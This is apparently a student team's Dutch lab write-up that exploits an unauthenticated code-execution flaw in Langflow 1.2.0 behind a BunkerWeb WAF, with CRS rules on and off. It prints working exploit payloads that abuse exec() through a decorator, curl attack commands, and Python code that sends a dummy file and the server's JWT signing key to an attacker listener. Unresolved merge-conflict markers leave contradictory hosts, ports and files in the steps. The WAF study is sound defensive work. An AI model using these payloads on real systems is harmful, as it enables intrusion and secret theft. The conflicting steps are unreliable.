# Langflow CVE-2026-0770 met BunkerWeb als WAF: volledige labo-documentatie

Persoon 1 (technische opzet, exploit en WAF-test). Dit document is de basis voor het verslag van persoon 2 en het demo-script van persoon 3. Het beschrijft wat we doen, in welke volgorde, wat elk stuk code doet, en waarom het zo werkt.

Keuzes en alternatieven staan apart in `KEUZES.md`.

---

## 1. Samenvatting in een oogopslag

1. We draaien de kwetsbare Langflow 1.2.0 in een Docker-container, zonder poort naar de host.
2. We zetten BunkerWeb 1.6.8 ervoor als reverse proxy en WAF. Alleen BunkerWeb is bereikbaar op `127.0.0.1:8081`.
3. De aanvaller (wij, vanaf de host) stuurt een Python-payload in JSON naar `/api/v1/validate/code`. Die payload gaat eerst langs BunkerWeb.
4. Langflow voert de payload uit. Het bewijs van uitvoering is een bestand met de uitvoer van `id`.
5. De payload stuurt daarna neptestdata terug naar een listener op de host. Dat is de exfiltratie.
6. We testen twee keer: met de standaard OWASP CRS-regels aan (geblokkeerd, 403) en uit (doorgelaten, 200).

Wat we wel en niet bewijzen:
- Wel: de kwetsbaarheid is aanwezig in deze versie, de exploit werkt via de proxy zonder login, en de standaard WAF-regels blokkeren deze twee payloads.
- Niet: dat BunkerWeb alle varianten van deze aanval tegenhoudt, dat we de exacte fixversie kennen, en dat deze opstelling op een echte productieomgeving lijkt.

---

## 2. Opstelling

### 2.1 Architectuur

```
  AANVALLER (host, Windows, 127.0.0.1)
  |
  |  [A] Recon, Initial Access, Execution: HTTP POST
  |      naar 127.0.0.1:8081, Host: lab.local
  v
+---------------------------------+        Docker-netwerk bw-services
| bunkerweb-lab                   |        subnet 10.20.30.0/24
| BunkerWeb all-in-one 1.6.8      |
| Nginx + ModSecurity + OWASP CRS |  [B] reverse proxy naar langflow:7860
+---------------------------------+ -----------------------------+
                                                                |
                                                                v
                                    +-------------------------------------+
                                    | langflow-lab                        |
                                    | Langflow 1.2.0 (kwetsbaar)          |
                                    | geen gepubliceerde poort            |
                                    | extra_hosts: host.docker.internal   |
                                    +-------------------------------------+
                                                                |
  [C] Exfiltratie: de RCE stuurt POST naar                      |
      http://host.docker.internal:9000/upload  <----------------+
                                |
                                v
  AANVALLER (host, 127.0.0.1:9000)
  exfil/listener.py, bewaart de ontvangen body in exfil/ontvangen/
```

De pijlen komen overeen met de code en de compose:
- `[A]` is de enige ingang vanaf de host. In de compose is `127.0.0.1:8081:8080` de enige `ports`-regel.
- `[B]` staat in de compose als `lab.local_REVERSE_PROXY_HOST: "http://langflow:7860"`.
- `[C]` staat in de payload als `http://host.docker.internal:9000/upload`. `host.docker.internal` wordt via `extra_hosts: host.docker.internal:host-gateway` naar de host gerouteerd.

### 2.2 Wat draait en waar

| Onderdeel | Image of bestand | Netwerk | Gepubliceerde poort | Rol |
|---|---|---|---|---|
| `bunkerweb-lab` | `bunkerity/bunkerweb-all-in-one:1.6.8` | `bw-services` | `127.0.0.1:8081` | WAF en reverse proxy |
| `langflow-lab` | `langflowai/langflow:1.2.0` | `bw-services` | geen | Kwetsbare applicatie |
| Listener | `exfil/listener.py` (Python op de host) | host, `127.0.0.1:9000` | n.v.t. | Ontvanger van de exfiltratie |
| Compose | `docker-compose.yml` | n.v.t. | n.v.t. | Beschrijft de containers en het netwerk |

### 2.3 Versies

| Component | Versie | Hoe vastgesteld |
|---|---|---|
| Langflow | 1.2.0 | `GET /api/v1/version` via de proxy geeft `{"version":"1.2.0",...}` |
| BunkerWeb | 1.6.8 | Image-tag in de compose |
| OWASP CRS | 4.23.0 | Staat in de WAF-logs (`OWASP_CRS/4.23.0`) |
| Docker | 29.10.1, Compose v5.8.1 | `docker --version`, `docker compose version` |
| Python (listener) | 3.14 | `/c/Python314/python` |

---

## 3. Bestanden in de repo en wat ze doen

| Bestand | Wat het is | Wanneer je het gebruikt |
|---|---|---|
| `docker-compose.yml` | Beschrijft de drie services, het netwerk en de poorten | Altijd, bij `docker compose up` |
| `exfil/listener.py` | Kleine HTTP-server op de host die POST-data opslaat | Voor de exfiltratiestap |
| `exfil/ontvangen/` | Map met alles wat de listener ontvangen heeft | Als bewijs |
| `payloads/uitvoering.json` | Payload die `id` uitvoert en het resultaat in een bestand zet | Voor fase Execution |
| `payloads/exfiltratie.json` | Payload die neptestdata naar de listener stuurt | Voor fase Exfiltration (neptestdata) |
| `payloads/exfiltratie-serverdata.json` | Payload die het echte serverbestand `secret_key` naar de listener stuurt | Voor fase Exfiltration (echte serverdata, het sterkste bewijs) |
| `KEUZES.md` | Waarom we deze CVE, opstelling en aanpak kozen | Voor het verslag |
| `DOCUMENTATIE.md` | Dit bestand | Voor de hele uitleg |

Sinds de laatste herstart zijn er ook logbestanden in `exfil/` (`listener.log`, `listener2.log`). Die bevatten de output van de listener.

---

## 4. Volgorde van uitvoering (reproduceerbaar)

Voer deze stappen uit in deze volgorde. Elke stap heeft een verwacht resultaat, zodat je weet of het goed ging.

> Opstelling: **victim** = Ubuntu (`172.16.120.128`), draait de Docker-stack. **aanvaller** = Kali (`172.16.120.136`), draait de listener en stuurt de aanvallen. De aanval-curls gaan vanaf Kali naar het victim-IP op poort `8080`, met de map `~/LangflowLab` als werkmap (de payload-paden zijn relatief). Elk blok is gemarkeerd met waar je het uitvoert.

**Stap 1: Docker draait. [op de victim / Ubuntu]**
```bash
docker info --format "{{.ServerVersion}}"
```
Verwacht: een versienummer. Zo niet, start de Docker-service (`sudo systemctl start docker`).

**Stap 2: de listener starten (aparte terminal, laat hem open staan). [op Kali]**
```bash
cd ~/LangflowLab/exfil
python3 listener.py
```
Verwacht: de terminal blijft wachten. De listener luistert op `0.0.0.0:9000` en ontvangt dus verbindingen van de victim-VM.

**Stap 3: de stack starten. [op de victim / Ubuntu]**
```bash
cd ~/langflow
docker compose up -d
```
Verwacht: de containers `bunkerweb-lab` en `langflow-lab` staan op `Started`.

<<<<<<< Updated upstream
**Stap 4: wachten tot BunkerWeb klaar is.** Zolang de config genereert, geeft BunkerWeb een wachtpagina met de titel "Generating..." en HTTP 200. Dat is niet echt. Controleer daarom op de inhoud, niet alleen op de statuscode.
```powershell
curl.exe -s -H "Host: lab.local" http://127.0.0.1:8081/api/v1/version
=======
**Stap 4: wachten tot BunkerWeb klaar is (reconnaissance). [op Kali]** Zolang de config genereert, geeft BunkerWeb een wachtpagina met de titel "Generating..." en HTTP 200. Dat is niet echt. Controleer daarom op de inhoud, niet alleen op de statuscode.
```bash
cd ~/LangflowLab
curl -s -H "Host: lab.local" http://172.16.120.128:8080/api/v1/version
>>>>>>> Stashed changes
```
Verwacht: `{"version":"1.2.0","main_version":"1.2.0","package":"Langflow"}`. Als je "Generating" ziet, wacht 10 seconden en probeer opnieuw.

**Stap 5: Langflow-versie vastleggen (reconnaissance).** Dat is stap 4 hierboven. Het resultaat is het bewijs voor de fase Reconnaissance.

<<<<<<< Updated upstream
**Stap 6: aanval met CRS aan (standaard).** Dit is de baseline: BunkerWeb moet blokkeren.
```powershell
curl.exe -s -o NUL -w "%{http_code}" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://127.0.0.1:8081/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
=======
**Stap 6: aanval met CRS aan (standaard). [op Kali]** Dit is de baseline: BunkerWeb moet blokkeren.
```bash
cd ~/LangflowLab
curl -s -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
>>>>>>> Stashed changes
```
Verwacht: `403`. Controleer ook dat er geen bestand is — **[op de victim]** `docker exec langflow-lab sh -c "cat /tmp/bewijs.txt"` moet een fout geven.

**Stap 7: aanval met CRS uit.** Pas op de **victim** in `docker-compose.yml` bij `bunkerweb` de regel `USE_MODSECURITY_CRS` aan naar `"no"`, en herstart. **[op de victim / Ubuntu]**
```bash
cd ~/langflow
docker compose up -d bunkerweb
```
<<<<<<< Updated upstream
Wacht daarna opnieuw op de versie-response uit stap 4. Voer dan de aanval uit:
```powershell
curl.exe -s -o NUL -w "%{http_code}" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://127.0.0.1:8081/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
=======
Wacht daarna opnieuw op de versie-response uit stap 4. Voer dan de aanval uit. **[op Kali]**
```bash
cd ~/LangflowLab
curl -s -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
```
Controleer het bewijs — **[op de victim]**
```bash
>>>>>>> Stashed changes
docker exec langflow-lab sh -c "cat /tmp/bewijs.txt"
```
Verwacht: `200` en `uid=1000(user) gid=0(root) groups=0(root)`.

<<<<<<< Updated upstream
**Stap 8: exfiltratie met CRS uit.**
```powershell
curl.exe -s -o NUL -w "%{http_code}" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://127.0.0.1:8081/api/v1/validate/code --data-binary "@payloads/exfiltratie.json"
docker exec langflow-lab sh -c "cat /tmp/dummy.txt"
dir exfil\ontvangen
=======
**Stap 8: exfiltratie `/etc/passwd` met CRS uit. [op Kali]** De payload leest een bestand dat al op de server staat en stuurt het naar de listener.
```bash
cd ~/LangflowLab
curl -s -o /dev/null -w "%{http_code}\n" -H "Host: lab.local" -H "Content-Type: application/json" -X POST http://172.16.120.128:8080/api/v1/validate/code --data-binary "@payloads/exfiltratie-passwd.json"
cat exfil/ontvangen/*
>>>>>>> Stashed changes
```
Verwacht: `200`, en de inhoud van `/etc/passwd` in een nieuw bestand in `exfil/ontvangen/`. In de listener-terminal verschijnt een regel `ontvangen <N> bytes van 172.16.120.128`.

**Stap 9: CRS weer aan.** Zet op de **victim** `USE_MODSECURITY_CRS` terug naar `"yes"`, herstart `bunkerweb`, wacht op de versie-response, en herhaal stap 6 en 8. Verwacht: beide `403`.

**Stap 10: opruimen.** Zie sectie 11.

---

## 5. Het aanvalsplan per MITRE-fase

De fases volgen de opdracht. Per fase: doel, wat we sturen, wat er in de container gebeurt, en het bewijs.

### 5.1 Reconnaissance

- **Doel:** vaststellen of de doelapplicatie bereikbaar is en welke versie draait.
- **Wat we sturen:** `GET /api/v1/version` via BunkerWeb.
- **Wat er gebeurt:** BunkerWeb verwerkt de GET-request (geen body, dus de WAF-regels voor JSON-bodies doen niets). Nginx stuurt de request door naar `langflow:7860`. Langflow geeft zijn eigen versie terug.
- **Bewijs:** `{"version":"1.2.0",...}`.
- **Beperking:** dit is een versie-check, geen zoektocht naar andere endpoints. Dat hebben we niet gedaan.

### 5.2 Resource Development

- **Doel:** de payload voorbereiden.
- **Wat we maken:** twee JSON-bestanden in `payloads/`, elk met één veld `code`. Die staan in sectie 6.
- **Wat we aanpasten:** de standaard payloads uit de bronnen gebruikten `os.popen` op moduleniveau, en een reverse shell. Dat werkt niet in deze versie (zie 6.4), en een reverse shell is niet nodig voor het bewijs. We hebben de payload daarom aangepast naar een decorator, met een bestand als bewijs.
- **Bewijs:** de bestanden zelf, en de tests die laten zien dat ze werken.

### 5.3 Initial Access

- **Doel:** code kunnen uitvoeren op de server, zonder login, via de openbare ingang.
- **Wat we sturen:** de payload `uitvoering.json` als POST naar `/api/v1/validate/code` via BunkerWeb.
- **Wat er gebeurt:**
  1. BunkerWeb ontvangt de request op `127.0.0.1:8081`.
  2. ModSecurity inspecteert de body (JSON wordt geparsed, het veld `code` wordt `ARGS:json.code`).
  3. Als de CRS-regels een score halen van 5 of meer, geeft BunkerWeb een 403 en stopt de request.
  4. Anders stuurt Nginx de request door naar Langflow.
- **Bewijs:** met CRS aan: 403, en geen bestand. Met CRS uit: 200, en het bestand bestaat.

### 5.4 Execution

- **Doel:** aantonen dat de server de code daadwerkelijk uitvoert.
- **Wat er gebeurt:** de decorator-regel roept `exec` aan met de string `import os;os.system('id > /tmp/bewijs.txt')`. Het commando `id` schrijft zijn uitvoer naar `/tmp/bewijs.txt`.
- **Bewijs:** `docker exec langflow-lab cat /tmp/bewijs.txt` geeft `uid=1000(user) gid=0(root) groups=0(root)`.
- **Waarom root-groep:** de container draait als gebruiker `user` (uid 1000) die lid is van de groep `root` (gid 0). Dat is een gegeven van de image, niet iets wat wij hebben ingesteld.

### 5.5 Exfiltration

- **Doel:** aantonen dat data uit de server naar de aanvaller kan.
- **Wat er gebeurt:** de payload maakt `/tmp/dummy.txt` aan met de tekst `NEP-TESTDATA-001`, leest het bestand terug, en stuurt de inhoud als POST naar `http://host.docker.internal:9000/upload`.
- **Waarom Python:** de container heeft geen `curl` of `wget`. Python heeft `urllib` standaard.
- **Bewijs:** de listener ontvangt 16 bytes, en het bestand in `exfil/ontvangen/` bevat `NEP-TESTDATA-001`.
- **Let op:** de data is nep. Er staan geen echte persoonsgegevens in, zoals de opdracht vraagt.

**Exfiltratie van echte serverdata (de sterkere variant).** Het neptestbericht bewijst alleen dat de payload iets kan versturen, niet dat we iets uit de server halen. Daarom exfiltreren we ook een bestand dat Langflow zelf aanmaakt:
- Bestand: `/app/data/.cache/langflow/secret_key`, 43 bytes. Langflow maakt dit bestand zelf aan als het nog niet bestaat (`services/settings/auth.py`, functie `get_secret_key`). De inhoud is de waarde van `SECRET_KEY`. Die wordt gebruikt om JWT-tokens te ondertekenen en te controleren (`services/auth/utils.py`, regels 105 tot 205) en om de Fernet-sleutel af te leiden waarmee API-sleutels versleuteld worden (regel 365 tot 367).
- Waarom dit zwaar weegt: wie deze sleutel heeft, kan geldige tokens maken. Dat is een impact die verder gaat dan het lezen van een bestand. Dat tokens vervalsen testen we niet. Het is buiten de scope van de opdracht en het is niet nodig om de impact aan te tonen.
- Payload: `payloads/exfiltratie-serverdata.json`. Die leest de bytes van het bestand en stuurt ze als body naar de listener. Er staat geen dummy-data in de payload.
- Bewijs: de SHA-256 van het bestand op de server is gelijk aan de SHA-256 van het ontvangen bestand. Die hashes zijn in deze sessie vergeleken, en ze kwamen overeen (`faea026d...d193`).
- De waarde van het geheim staat bewust niet in dit document. Alleen de hash. Het is een labsleutel, maar behandel hem zoals een echt geheim.

### 5.6 Het BunkerWeb-resultaat (punt 7 van de opdracht)

| Stap | CRS aan | CRS uit |
|---|---|---|
| Uitvoering (5.4) | 403, geen bestand | 200, `id` uitgevoerd |
| Exfiltratie, neptestdata (5.5) | 403, geen bestand | 200, `NEP-TESTDATA-001` ontvangen |
| Exfiltratie, echte serverdata (5.5) | 403, niets ontvangen | 200, 43 bytes ontvangen, SHA-256 gelijk aan de server |

De regels die afgingen bij de geblokkeerde requests staan in sectie 7.

---

## 6. Hoe de code werkt

Deze sectie beschrijft precies wat de code doet. Alles is gecontroleerd tegen de broncode van Langflow 1.2.0 in de container, bestand `langflow/utils/validate.py`, en tegen het bestand `langflow/api/v1/validate.py`.

### 6.1 Het endpoint

`langflow/api/v1/validate.py` definieert:

```python
@router.post("/code", status_code=200)
async def post_validate_code(code: Code) -> CodeValidationResponse:
    try:
        errors = validate_code(code.code)
        return CodeValidationResponse(
            imports=errors.get("imports", {}),
            function=errors.get("function", {}),
        )
    except Exception as e:
        ...
```

Wat dit betekent:
- `POST /api/v1/validate/code` ontvangt een JSON-body. FastAPI zet die om naar het model `Code`.
- Het model `Code` heeft één veld: `code: str`. Andere JSON-velden worden genegeerd. Daarom doet `exec_globals` in onze payloads niets. We hebben dat veld eerst wel meegestuurd, maar hebben het weggehaald omdat het misleidend was.
- Er is geen authenticatie. De route heeft geen dependency die een login of token controleert.
- De functie `validate_code(code.code)` doet het echte werk. De uitkomst gaat terug als JSON met de velden `imports` en `function`.

### 6.2 De validator, stap voor stap

`langflow/utils/validate.py`, functie `validate_code(code)`:

**Stap A: parsen.** `tree = ast.parse(code)` maakt van de tekst een boomstructuur (AST) van Python-statements. Dit voert nog niets uit. Als de syntaxis fout is, wordt de fout teruggegeven en stopt het.

**Stap B: imports.** De validator loopt over `tree.body` (de statements op moduleniveau). Voor elk `ast.Import` roept hij `importlib.import_module(...)` aan. Dat laadt het module. Dat gebeurt dus echt. Een niet-bestaand module geeft een foutmelding in `imports`.

**Stap C: functiedefinities.** Dit is de kwetsbare stap. Voor elk statement dat een `ast.FunctionDef` is:
```python
code_obj = compile(ast.Module(body=[node], type_ignores=[]), "<string>", "exec")
try:
    exec(code_obj)
except Exception as e:
    errors["function"]["errors"].append(str(e))
```
- `node` is de volledige functiedefinitie, inclusief alle decorators.
- `compile` maakt er bytecode van.
- `exec(code_obj)` voert die bytecode uit, **zonder eigen globals**. Dat betekent dat de code draait in de globals van de module `validate.py` zelf.
- Elke fout wordt opgevangen en in de response teruggegeven. Daarom zien we een foutmelding in plaats van een 500.

**Wat niet wordt uitgevoerd:** alle andere statements op moduleniveau (bijvoorbeeld `x = os.popen("id")`) worden nooit uitgevoerd. Alleen `Import` en `FunctionDef` worden aangeraakt. Dat verklaart waarom onze eerste payload faalde.

### 6.3 Waarom de decorator de code uitvoert

Python voert een decorator uit op het moment dat de `def` wordt uitgevoerd. In onze payload:

```python
@exec("import os;os.system('id > /tmp/bewijs.txt')")
def f(): pass
```

Dit gebeurt in deze volgorde:
1. `ast.parse` maakt van dit een `FunctionDef` met de naam `f`, en de decorator is de expressie `exec("...")`.
2. De validator compileert die `FunctionDef` en voert hem uit met `exec(code_obj)`.
3. Bij het uitvoeren van de `def` wordt eerst de decorator-expressie geëvalueerd. Dat is een aanroep van de ingebouwde `exec` met onze string.
4. De string `import os;os.system('id > /tmp/bewijs.txt')` wordt uitgevoerd. `os.system` schrijft de uitvoer van `id` naar het bestand.
5. `exec` geeft `None` terug. Python probeert dan `None(f)` aan te roepen, omdat `None` de decorator is.
6. Dat geeft `TypeError: 'NoneType' object is not callable`. Dat is precies de foutmelding die we zien. De validator vangt die op en zet hem in de response.

Het bewijs staat dus in het bestand, en de foutmelding in de response is een bijproduct.

### 6.4 Waarom `os.popen` op moduleniveau niet werkte

Een payload zoals `import os\nresult = os.popen("id").read()` heeft `result = ...` als statement op moduleniveau. Zoals in 6.2 staat, voert de validator dat statement nooit uit. Alleen de decorator van een functie wordt uitgevoerd. Vandaar de keuze voor een decorator.

### 6.5 Het uitvoer-payload

```json
{"code":"@exec(\"import os;os.system('id > /tmp/bewijs.txt')\")\ndef f(): pass"}
```

Na JSON-decoding is de code:
```
@exec("import os;os.system('id > /tmp/bewijs.txt')")
def f(): pass
```

### 6.6 Het exfiltratie-payload

```json
{"code":"@exec(\"import urllib.request as u;open('/tmp/dummy.txt','w').write('NEP-TESTDATA-001');u.urlopen(u.Request('http://host.docker.internal:9000/upload', data=open('/tmp/dummy.txt','rb').read(), method='POST'))\")\ndef f(): pass"}
```

Na JSON-decoding is de string in de decorator:
```python
import urllib.request as u
open('/tmp/dummy.txt','w').write('NEP-TESTDATA-001')
u.urlopen(u.Request('http://host.docker.internal:9000/upload',
                    data=open('/tmp/dummy.txt','rb').read(),
                    method='POST'))
```
Wat elke regel doet:
- Regel 1: laadt de HTTP-client van de standaardbibliotheek.
- Regel 2: schrijft de neptestdata naar een bestand in de container.
- Regel 3: leest het bestand terug en stuurt het als body van een POST naar de listener.

`host.docker.internal` is een naam die Docker Desktop oplost naar de host. Door `extra_hosts: host.docker.internal:host-gateway` in de compose weet de container die naam ook op Linux-achtige setups.

### 6.7 De listener (`exfil/listener.py`)

Kern van het script:
- `HTTPServer(("127.0.0.1", 9000), Handler)`: luistert alleen op de loopback-interface van de host. Dat is veilig: andere machines op het netwerk bereiken hem niet.
- `do_POST`: leest de `Content-Length`-header, leest de body, schrijft die naar `exfil/ontvangen/ontvangen-<tijdstempel>.txt`, print een regel naar de terminal, en antwoordt met 200.
- `log_message` is leeggemaakt, zodat de standaard-logregels van de server niet de terminal vullen.

Wat je ziet als het werkt: een regel `ontvangen 16 bytes van 127.0.0.1 -> ...`. Het IP is `127.0.0.1` omdat Docker Desktop het verkeer van de container via de host-gateway naar de loopback van de host stuurt.

---

## 7. Resultaten

### 7.1 Getest en bevestigd

| Test | Route | CRS | HTTP | Resultaat |
|---|---|---|---|---|
| Versie-endpoint | BunkerWeb | aan | 200 | `{"version":"1.2.0",...}` |
| Uitvoering (controle) | Direct in netwerk | n.v.t. | 200 | `uid=1000(user) gid=0(root)` in `/tmp/bewijs.txt` |
| Uitvoering | BunkerWeb | aan | 403 | Geblokkeerd, geen bestand |
| Uitvoering | BunkerWeb | uit | 200 | `uid=1000(user) gid=0(root)` |
| Exfiltratie (controle) | Direct in netwerk | n.v.t. | 200 | Listener ontvangt 16 bytes |
| Exfiltratie | BunkerWeb | aan | 403 | Geblokkeerd, geen dummy-bestand |
| Exfiltratie | BunkerWeb | uit | 200 | Dummy aangemaakt, `NEP-TESTDATA-001` ontvangen |
| Exfiltratie echte serverdata | BunkerWeb | aan | 403 | Geblokkeerd, niets ontvangen |
| Exfiltratie echte serverdata | BunkerWeb | uit | 200 | 43 bytes ontvangen, SHA-256 gelijk aan `secret_key` op de server |

De payloads in deze tabel zijn de definitieve versies zonder `exec_globals`. Daar is de test in deze sessie opnieuw op gedaan.

### 7.2 WAF-regels die afgingen

Uit de logs van de geblokkeerde requests:

| Regel-ID | Naam | Wat het detecteert |
|---|---|---|
| `933160` | PHP Injection Attack, High-Risk PHP Function Call Found | Functies zoals `popen` of `system` in de body |
| `930120` | OS File Access Attempt | Toegang tot bestanden of paden op het systeem |
| `949110` | Inbound Anomaly Score Exceeded (totaal 5) | De drempel. Pas als de totaalscore 5 haalt, wordt de request geblokkeerd |

Lees dit zo: de CRS-regels geven punten. Ze blokkeren niet elk afzonderlijk. Bij 5 punten of meer blokkeert BunkerWeb.

### 7.3 Wat dit NIET bewijst

- Dat BunkerWeb ook varianten van deze aanval tegenhoudt. We hebben twee specifieke payloads getest.
- Dat CRS-bypasses niet bestaan. We hebben niet gezocht naar obfuscatie of alternatieve functies.
- Welke versie de fix bevat. De bronnen geven 1.7.4 of 1.10.1 op, en die kunnen we niet bevestigen. Wat we wel bewijzen: 1.2.0 is kwetsbaar.

### 7.4 Dubbele regels in de listener

In de CRS-uit-test heeft de listener soms twee keer 16 bytes ontvangen. Dat komt doordat de wachtloop in een eerdere test de payload al een keer heeft verstuurd. Het is geen dubbele exfiltratie in de aanval, maar een gevolg van de test. In het verslag noemen we dat niet als dubbel.

### 7.5 Eerder gebruikte opzet (niet meer gebruiken)

De eerste exfiltratie-test liep vanuit een listener-container binnen het Docker-netwerk, en stuurde de payload rechtstreeks naar `langflow:7860` zonder BunkerWeb. Dat was niet de juiste keten: de opdracht vraagt om de aanval via de openbare ingang. Die opzet is vervangen door de host-listener en de route via BunkerWeb. Gebruik de nieuwe opzet.

---

## 8. Waarom deze aanpak

Korte samenvatting. De uitgebreide afwegingen staan in `KEUZES.md`.

- **Aanval via BunkerWeb:** de opdracht vraagt om BunkerWeb voor de applicatie. Een aanval die er omheen gaat, bewijst niets over de WAF.
- **Twee keer testen (CRS aan en uit):** dan is het verschil echt de WAF en niet iets anders. De enige variabele die wijzigt is `USE_MODSECURITY_CRS`.
- **Bewijs als bestand, niet als statuscode:** een 200 kan ook een wachtpagina zijn, of een fout die de applicatie opvangt. Een bestand bewijst dat de code echt draait.
- **Decorator als payload:** dat is de enige route die in deze versie een uitvoer geeft. Dat staat in de broncode (6.2 en 6.3).
- **Neptestdata:** de opdracht vraagt om testdata. We gebruiken `NEP-TESTDATA-001`, geen echte data.
- **Listener op de host, niet in Docker:** de aanvaller staat buiten de opstelling. Anders bewijs je niets over exfiltratie naar buiten.
- **Vast subnet:** Docker had geen vrije adresruimte meer. Het vaste subnet voorkomt dat de aanmaak faalt.
- **All-in-one BunkerWeb:** één container, minder configuratie. De opdracht zegt zelf dat dat de eenvoudigste keuze is.

---

## 9. Bekende beperkingen

- De fixversie van CVE-2026-0770 is niet bevestigd. Bronnen zeggen 1.7.4 of 1.10.1. De NVD-pagina kon ik niet lezen omdat hij via JavaScript wordt geladen.
- De CVSS 9.8 komt uit meerdere secundaire bronnen en uit de ZDI-advisory. Die is niet rechtstreeks in NVD gecontroleerd.
- Er is maar één Langflow-versie getest (1.2.0).
- Er is maar één WAF-configuratie getest (BunkerWeb 1.6.8 met CRS 4.23.0, standaard instellingen).
- De listener draait alleen zolang het Python-proces actief is. Na een herstart van de PC moet je hem opnieuw starten.
- De onderwijsafspraak is nog niet bevestigd door de docent. Vooral of een container-opstelling van een CVE-versie als lab mag gelden.

---

## 10. Open punten

- Fixversie controleren tegen de officiële Langflow GitHub-advisory of de release notes.
- Verslag schrijven (maximaal 800 woorden, zonder screenshots, architectuurtekening en AI-verantwoording).
- Architectuurtekening maken in draw.io of Excalidraw, op basis van sectie 2.
- AI-verantwoording schrijven.
- Demo-script voor persoon 3 uitschrijven op basis van sectie 4 en 5.
- Docent vragen of de opstelling mag.

---

## 10b. Bewijs met echte serverdata (hash-vergelijking)

Dit is de controle die laat zien dat de exfiltratie echt is. Met CRS uit, en na het versturen van `payloads/exfiltratie-serverdata.json` via de proxy:

```powershell
# hash op de server
docker exec langflow-lab sh -c "sha256sum /app/data/.cache/langflow/secret_key"
# hash van het nieuwste ontvangen bestand op de host
$f = Get-ChildItem exfil\ontvangen | Sort-Object LastWriteTime | Select-Object -Last 1
Get-FileHash $f.FullName -Algorithm SHA256
```

Verwacht: de twee hashes zijn gelijk. Bij ons zijn ze gelijk: `faea026db5b2b8674763571dd220593c6f2d61cc33c642a2424c4f7e1fe0d193`, 43 bytes.

## 10c. HTTPS-variant: aanval over TLS, zonder BunkerWeb

Vraag: werkt de aanval ook als de aanvaller via HTTPS praat? Antwoord: ja, dat is getest. Deze test zit er bewust omheen BunkerWeb heen, zodat we zeker weten dat de kwetsbaarheid zelf over TLS bereikbaar is.

**Opzet:** Caddy 2 staat als TLS-eindpunt voor Langflow. Caddy is de enige HTTPS-ingang, en stuurt door naar `langflow:7860` binnen het Docker-netwerk.

- `caddy/Caddyfile`:
  ```
  localhost:443 {
  	tls internal
  	reverse_proxy langflow:7860
  }
  ```
  `tls internal` laat Caddy een eigen (zelf-ondertekend) certificaat maken voor `localhost`.
- De service `caddy` in `docker-compose.yml` staat in het profiel `https`. Hij start dus niet vanzelf, en poort `127.0.0.1:8443` is alleen op de host open.

**Starten:**
```powershell
docker compose --profile https up -d
```

**Testen:**
```powershell
curl.exe -sk --resolve localhost:8443:127.0.0.1 https://localhost:8443/api/v1/version
curl.exe -sk --resolve localhost:8443:127.0.0.1 -H "Content-Type: application/json" -X POST https://localhost:8443/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
docker exec langflow-lab sh -c "cat /tmp/bewijs.txt"
```
Verwacht: versie `1.2.0`, dan `200`, en `uid=1000(user) gid=0(root) groups=0(root)`.

**Resultaat (in deze sessie getest):**
- Versie-endpoint over HTTPS: 200, `{"version":"1.2.0",...}`.
- Uitvoering over HTTPS: 200, `uid=1000(user) gid=0(root) groups=0(root)` in `/tmp/bewijs.txt`.
- Exfiltratie van `secret_key` over HTTPS: 200. De listener ontving 43 bytes, en de SHA-256 is gelijk aan die van het bestand op de server.

**Wat dit wel en niet laat zien:**
- De kwetsbaarheid is onafhankelijk van het transportprotocol. HTTPS maakt de aanval niet moeilijker: de payload zit gewoon in de versleutelde body.
- De exfiltratie gaat van de container naar de host nog over HTTP. Alleen de binnenkomende aanval is HTTPS.
- Er is geen WAF in deze route. Dit is een controle, geen onderdeel van de BunkerWeb-test.

**BunkerWeb over TLS is ook getest, zie sectie 10d.**

**Let op bij het testen:**
- `--resolve localhost:8443:127.0.0.1` is nodig, omdat Caddy een hostnaam verwacht via SNI. Met alleen `127.0.0.1` in de URL geeft de TLS-handshake "internal error". Dat is de reden dat het site-adres `:443` in de Caddyfile niet werkte.
- `-k` is nodig omdat het certificaat zelf-ondertekend is.

## 10d. BunkerWeb over HTTPS: de WAF ziet de payload na het ontsleutelen

**Poorten.** Poort 8080 op de host is bezet door Keycloak uit een ander project. Daarom gebruiken we:
- `127.0.0.1:8081`: BunkerWeb HTTP (geeft een 301 naar HTTPS).
- `127.0.0.1:8444`: BunkerWeb HTTPS.
- `127.0.0.1:8443`: Caddy (sectie 10c).

**Compose:** BunkerWeb krijgt `GENERATE_SELF_SIGNED_SSL: "yes"`, zodat hij een eigen zelf-ondertekend certificaat maakt. Daarmee draait HTTPS, zonder Let's Encrypt.

**Testen** (`--resolve` en `-k` zijn nodig, net als bij Caddy):
```powershell
curl.exe -sk --resolve lab.local:8444:127.0.0.1 https://lab.local:8444/api/v1/version
curl.exe -sk -o NUL -w "%{http_code}" --resolve lab.local:8444:127.0.0.1 -H "Content-Type: application/json" -X POST https://lab.local:8444/api/v1/validate/code --data-binary "@payloads/uitvoering.json"
```

**Resultaten (in deze sessie getest):**

| Test | CRS | Resultaat |
|---|---|---|
| Versie via HTTPS | aan | 200, `1.2.0` |
| Uitvoering via HTTPS | aan | 403, geen bestand |
| Exfiltratie via HTTPS | aan | 403, niets ontvangen |
| Uitvoering via HTTPS | uit | 200, `uid=1000(user) gid=0(root)` |
| Exfiltratie via HTTPS | uit | 200, 43 bytes, SHA-256 gelijk aan `secret_key` op de server |

**Wat dit betekent voor het verslag:** BunkerWeb beëindigt de TLS-sessie, en de CRS-regels inspecteren de payload daarna. Versleuteling op de verbinding verandert dus niets aan de WAF-blokkade. Dat is een concreet, getest punt. Het geldt voor de twee payloads die we getest hebben, en niet voor bypasses.

**Let op:** het certificaat is zelf-ondertekend. In een echte omgeving zou je een geldig certificaat gebruiken.

## 11. Opruimen

Stop de listener in zijn terminal met Ctrl+C. Stop de stack met:

```powershell
docker compose down -v
```

`-v` verwijdert de volumes met de BunkerWeb-config en de Langflow-data. Als je die wilt bewaren, laat `-v` weg.

